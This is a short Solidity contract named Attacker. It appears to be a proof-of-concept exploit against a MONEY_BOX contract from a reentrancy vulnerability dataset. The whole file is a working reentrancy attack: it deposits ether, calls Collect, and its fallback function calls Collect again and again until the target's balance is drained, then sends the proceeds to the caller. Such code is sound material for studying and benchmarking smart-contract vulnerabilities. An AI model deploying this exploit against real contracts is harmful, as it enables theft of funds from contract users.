pragma solidity ^0.4.24;

import "../dataset/reentrancy/0xbe4041d55db380c5ae9d4a9b9703f1ed4e7e3888.sol";

contract Attacker {
    MONEY_BOX public target;
    uint public amount;

    function Attacker(address _t) public {
        target = MONEY_BOX(_t);
    }

    function deposit() public payable {
        amount = msg.value;
        target.Put.value(msg.value)(0);
    }

    function attack(uint _am) public {
        target.Collect(_am);
    }

    function collectBalance() public {
        msg.sender.transfer(address(this).balance);
    }

    function () public payable {
        if (address(target).balance >= amount && amount > 0) {
            target.Collect(amount);
        }
    }
}
